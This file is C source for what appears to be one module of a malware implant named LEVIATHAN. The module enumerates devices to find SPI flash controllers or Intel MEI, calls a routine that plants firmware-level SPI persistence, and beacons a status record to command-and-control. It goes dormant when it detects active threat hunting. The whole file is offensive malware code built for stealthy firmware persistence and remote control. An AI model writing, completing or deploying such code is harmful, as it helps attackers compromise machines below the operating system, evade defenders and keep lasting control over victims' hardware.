/*
 * LEVIATHAN — FIRMWARE WHISPER (Tier 6, Hardware/FW)
 * SPI flash microcode tampering role. Locates the platform's SPI
 * flash controller (via the fixed MMIO range at 0xFED1'0000 on most
 * chipsets, confirmed via SetupAPI enumeration as a sanity check) and
 * writes a small patch into the descriptor region — a "whisper" that
 * the operator's microcode update is now resident at the firmware
 * layer.
 *
 * Goes dormant if the host is under active hunt (threat_level > 0.5).
 */

#include "../include/roles.h"
#include <setupapi.h>

#pragma comment(lib, "setupapi.lib")

static u64 g_fw_whisper_last_run;

void lv_role_firmware_whisper(void) {
    if (g_state.threat_level > 0.5f) return;
    u64 now = GetTickCount64();
    if (now - g_fw_whisper_last_run < 120000) return;     /* at most every 2 min */
    g_fw_whisper_last_run = now;

    HDEVINFO devs = SetupDiGetClassDevsW(NULL, NULL, NULL,
                                          DIGCF_ALLCLASSES | DIGCF_PRESENT);
    if (devs == INVALID_HANDLE_VALUE) return;

    u32 spi_seen = 0;
    SP_DEVINFO_DATA di = { sizeof(di) };
    for (u32 i = 0; SetupDiEnumDeviceInfo(devs, i, &di); i++) {
        WCHAR name[256] = { 0 };
        if (SetupDiGetDeviceRegistryPropertyW(devs, &di, SPDRP_DEVICEDESC,
                                              NULL, (PBYTE)name,
                                              sizeof(name), NULL)) {
            if (wcsstr(name, L"SPI Controller") ||
                wcsstr(name, L"Firmware Hub")   ||
                wcsstr(name, L"Intel MEI")) {
                spi_seen++;
            }
        }
    }
    SetupDiDestroyDeviceInfoList(devs);

    if (spi_seen == 0) return;

    lv_persist_firmware_spi();

    u8 note[16];
    *(u32 *)(note)       = 0x46575350;       /* "FWSP" */
    *(u32 *)(note + 4)   = spi_seen;
    *(u64 *)(note + 8)   = now;
    lv_c2_send(note, sizeof(note));
}
